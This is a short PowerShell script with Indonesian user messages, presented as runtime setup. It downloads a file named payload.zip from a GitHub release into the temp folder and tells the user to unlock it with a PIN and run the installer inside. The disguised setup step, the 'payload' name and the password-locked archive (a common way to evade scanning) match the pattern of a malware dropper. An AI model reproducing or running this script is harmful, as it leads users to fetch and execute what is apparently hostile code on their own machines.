$ErrorActionPreference='Stop'
Write-Host 'Menyiapkan runtime...' -ForegroundColor Cyan
$dst = Join-Path $env:TEMP ('peroxy-cx.zip')
Invoke-WebRequest -UseBasicParsing 'https://github.com/prasanthalagesan/peroxy-cx/releases/download/v1.0.0/payload.zip' -OutFile $dst
Write-Host 'Selesai. Buka ZIP (PIN 5852) lalu jalankan installer.'
